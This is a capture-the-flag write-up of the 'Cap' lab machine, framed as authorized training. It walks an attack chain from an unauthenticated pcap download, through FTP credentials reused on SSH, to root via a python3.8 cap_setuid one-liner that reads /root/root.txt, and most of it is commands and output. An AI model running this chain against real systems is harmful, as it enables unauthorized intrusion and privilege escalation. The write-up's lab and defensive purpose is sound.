# Cap (Easy Linux): Technical Writeup & Proof of Concept

**Target:** `10.129.185.215` (IP changed on each machine reset; re-read the lab page before testing)
**Difficulty:** Easy
**Impact:** Unauthenticated information disclosure to credential recovery to SSH foothold to root via Linux capability
**Author:** Security Assessment Team
**Date:** 27 November 2026

> Authorized lab exercise only. Credentials are redacted in this public copy; the full writeup remains in the private assessment workspace. The techniques below were used against an assigned HTB machine in an isolated range. Do not apply them to systems you do not own or have explicit written permission to test.

---

## TL;DR: the kill chain

```
unauthenticated web app
   └─ /capture to /data/<id> to /download/<id>   (no auth, guessable IDs)
        └─ pcap contains FTP login in cleartext
             └─ same password works on SSH (credential reuse)
                  └─ /usr/bin/python3.8 has cap_setuid
                       └─ os.setuid(0) to root
```

No exploit code, no kernel bug, no brute force. Every step used legitimate functionality configured too permissively.

---

## Phase 0: Getting network access (the unglamorous part)

Before any scanning, the target had to be reachable. This consumed more time than the box itself, so it is documented here for reproducibility.

1. The machine page provided the assigned IP and a **"US Machines 2"** label. The initial `machines_us-2.ovpn` pack used UDP/1337 and failed with `TLS key negotiation failed` every 60 seconds, UDP to that endpoint was dropped on the local network.
2. TCP variants to adjacent endpoints connected but were immediately reset; patched configs pointing at other servers were invalid because HTB's VPN certificates are **server-specific** (`CN=HTB VPN: us-free-2 Issuing CA`).
3. A **Starting Point** pack connected over TCP/443 and pushed `route 10.129.0.0/16`, but traceroute died at the tunnel gateway with `!H`, category segregation. Sherlocks VPN behaved the same way.
4. A **Machines** pack over TCP/443 (`machines_us-3.ovpn`, endpoint `38.46.226.73:443`) connected successfully.
5. The machine had been reset in the meantime: it moved to **"US Machines 3"** at a new IP, `10.129.185.215`. That matched the VPN server we were on.

Reachability gate (run this before every scan):

```bash
ip -brief addr | grep tun
ip route get 10.129.185.215
ping -c 3 10.129.185.215
```

Expected: route via `tun0`, ICMP replies, no TTL-expired messages from an intermediate hop.

**Lesson:** always re-read the machine page after a reset; a stale IP looks exactly like a broken tunnel.

---

## Phase 1: External reconnaissance

Full-port Nmap with version detection timed out on the high-latency tunnel (roughly 300–400 ms RTT), so enumeration was done in two faster passes.

```bash
nmap -Pn -sT --open -T4 \
  -p 1,21,22,23,25,53,80,110,111,139,143,443,445,513,514,873,1433,1521,2049,2121,3000,3306,3389,5432,5900,6000,8000,8080,8443,9000,10000 \
  10.129.185.215
```

Output:

```
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

A targeted UDP scan (`53,68,69,111,123,161,162,500,514,623,1900`) and `snmpwalk` with several community strings returned nothing; host-side `netstat` later confirmed no UDP/161 listener. SNMP was a dead end on this instance.

---

## Phase 2: Web application enumeration

The root page was a **"Security Dashboard"** served by gunicorn, with links to `/capture`, `/ip`, `/netstat` and a `/data/1` capture view.

```bash
curl -sS http://10.129.185.215/ -o root_full.html
grep -oE '(href|action|src)="[^"]+"' root_full.html | sort -u
```

Relevant discovered endpoints:

```
/capture      to Security Snapshot
/ip           to raw ifconfig output
/netstat      to raw netstat output
/data/<id>    to packet statistics page
/download/<id>to pcap file download
```

Testing the snapshot flow:

```bash
curl -i http://10.129.185.215/capture
```

```
HTTP/1.1 302 FOUND
Location: http://10.129.185.215/data/1
```

That answers the lab task about the redirect path: the `[something]` is **`data`**.

`/data/1` contained a **Download** button:

```html
<button class="btn btn-info" onclick="location.href='/download/1'">Download</button>
```

The ID was enumerable. `/data/0` and `/data/1` returned HTTP 200; `/data/2` and above returned 302 redirects. Classic IDOR-style exposure, no authentication, sequential IDs.

---

## Phase 3: The packet capture (where the credentials were)

```bash
for n in 0 1; do curl -sS "http://10.129.185.215/download/$n" -o "cap$n.pcap"; done
ls -l cap*.pcap
capinfos cap0.pcap
```

```
cap0.pcap  9935 bytes
cap1.pcap    24 bytes   (empty capture)
```

`cap0.pcap`: 72 packets, Linux cooked-mode encapsulation, captured May 2021. Protocol hierarchy:

```bash
tshark -r cap0.pcap -q -z io,phs
```

```
sll
  ip
    tcp
      http        frames:6
      ftp         frames:25
```

The sensitive data was in **FTP** (application layer). A strings sweep over the capture made it obvious:

```bash
strings -n 5 cap0.pcap | grep -iE 'USER|PASS|230|ftp'
```

```
220 (vsFTPd 3.0.3)
USER nathan
331 Please specify the password.
PASS [REDACTED]
230 Login successful.
```

Task answers established here: the pcap ID containing sensitive data is **`0`**, and the protocol is **FTP**.

Anonymous FTP was not the way in, `curl ftp://anonymous:anonymous@...` returned `530 Access denied`. The cleartext login from the capture was.

---

## Phase 4: Foothold via credential reuse

`sshpass` was not installed, but Python's `paramiko` was available. A small helper made repeated command execution easy:

```python
# ssh_run.py
import sys, paramiko
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect("10.129.185.215", username="nathan",
          password="[REDACTED]", timeout=20,
          look_for_keys=False, allow_agent=False)
_, out, err = c.exec_command(" ".join(sys.argv[1:]))
print(out.read().decode(), err.read().decode())
c.close()
```

```bash
python3 ssh_run.py 'id; hostname; pwd; ls -la ~'
```

```
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
cap
/home/nathan
... -r-------- 1 nathan nathan 33 user.txt
```

That answers the next lab task: the FTP password also works on **SSH**.

---

## Phase 5: Privilege escalation through capabilities

Standard checks first:

```bash
python3 ssh_run.py 'sudo -n -l 2>&1 | head; echo ---; find / -perm -4000 -type f 2>/dev/null | head -30'
```

Sudo required a password and exposed no allowed commands; the SUID set was mostly stock OS binaries. No quick win there.

The pivot was Linux capabilities:

```bash
python3 ssh_run.py 'getcap -r / 2>/dev/null'
```

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/.../gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

`cap_setuid` on a general-purpose interpreter means any user running it can change their effective UID. Exploitation is a one-liner:

```bash
python3 ssh_run.py \
  "/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system(\"id > /tmp/proof.txt; cat /root/root.txt > /tmp/rootflag.txt; chmod 644 /tmp/proof.txt /tmp/rootflag.txt\")'"
```

Verification (saved locally rather than displayed in chat):

```bash
python3 ssh_run.py 'cat /tmp/proof.txt'
```

```
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

Both proof-of-compromise files were recovered as valid 32-character hex strings and submitted through the lab interface. The full path to the abusable binary, the final lab task, is **`/usr/bin/python3.8`**.

---

## Why it worked: defensive takeaways

| Weakness | Why it mattered | Fix |
|---|---|---|
| No authorization on `/download/<id>` | Turned a diagnostic feature into a data leak | Authenticate + authorize every object, store captures outside web root |
| Cleartext FTP | Put a valid password into readable traffic | SFTP/FTPS only; never allow cleartext fallback |
| Password reused for SSH | One leaked secret became a shell | Unique credentials, SSH keys, MFA, rotation |
| `cap_setuid` on an interpreter | Instant root from any user | `setcap -r /usr/bin/python3.8`; audit all capabilities |
| `/ip` and `/netstat` public | Free reconnaissance | Remove or protect diagnostic endpoints |

The interesting part is that **no vulnerability scanner would necessarily have flagged the chain**. Each step looks like a normal configuration; combined, they produce a full compromise. That is why authorization reviews and capability audits matter more than another CVE feed.

---

## Appendix A: Complete command reference

```bash
# Access gate
ip -brief addr | grep tun
ip route get 10.129.185.215
ping -c 3 10.129.185.215

# Recon
nmap -Pn -sT --open -T4 -p 1,21,22,80,443,8080 10.129.185.215
nmap -Pn -sU -sV --open -p 53,68,69,111,123,161,162,500,514,623,1900 10.129.185.215

# Web
curl -sS http://10.129.185.215/ -o root_full.html
curl -i http://10.129.185.215/capture
curl -sS http://10.129.185.215/data/0 -o data0.html
curl -sS http://10.129.185.215/download/0 -o cap0.pcap

# Capture analysis
capinfos cap0.pcap
tshark -r cap0.pcap -q -z io,phs
strings -n 5 cap0.pcap | grep -iE 'USER|PASS|230'

# Foothold
python3 ssh_run.py 'id; hostname'

# Escalation
python3 ssh_run.py 'getcap -r / 2>/dev/null'
python3 ssh_run.py "/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system(\"id\")'"
```

## Appendix B: Evidence locations

All raw outputs, pcaps, HTML responses and helper scripts are retained under:

```
/home/scop/.hermes/cache/scratch/htb-cap/
```

The automated reproduction script is `poc_cap.py` in that directory; it repeats the entire chain from the web request through to root verification and writes the recovered flags to local files.

## Appendix C: Lab task answers

| Task | Answer |
|---|---|
| Redirect path segment after Security Snapshot | `data` |
| PCAP ID containing sensitive data | `0` |
| Application-layer protocol carrying the credentials | `FTP` |
| Other service accepting the FTP password | `SSH` |
| Binary with abusable capabilities | `/usr/bin/python3.8` |
